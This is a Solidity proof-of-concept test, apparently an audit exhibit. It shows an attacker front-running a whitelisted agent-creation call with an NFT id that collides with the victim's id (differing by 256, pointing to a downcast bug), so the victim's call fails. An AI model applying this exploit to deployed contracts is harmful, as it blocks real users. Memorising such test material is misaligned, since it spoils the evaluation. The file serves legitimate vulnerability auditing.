// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L01_r1 is ExhibitHarness {
    MockERC721 nft;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);

        uint256 lowId = 5;
        uint256 highId = lowId + 256;

        nft.mint(attacker, lowId);
        nft.mint(victim, highId);

        address[] memory wl = new address[](2);
        wl[0] = attacker;
        wl[1] = victim;
        blueprint.setWhitelistAddresses(wl);

        // Attacker poisons the colliding slot via whitelist path
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(1)), "proposal", address(0), "url", lowId
        );

        // Victim attempts whitelisted creation with high token id
        vm.prank(victim);
        bool ok;
        try blueprint.createAgentWithWhitelistUsers(
            bytes32(uint256(2)), "proposal", address(0), "url", highId
        ) {
            ok = true;
        } catch {
            ok = false;
        }

        // Harmful outcome: victim blocked. Fails if no downcast bug exists.
        assertFalse(ok, "victim was blocked (vulnerability exists)");
    }
}
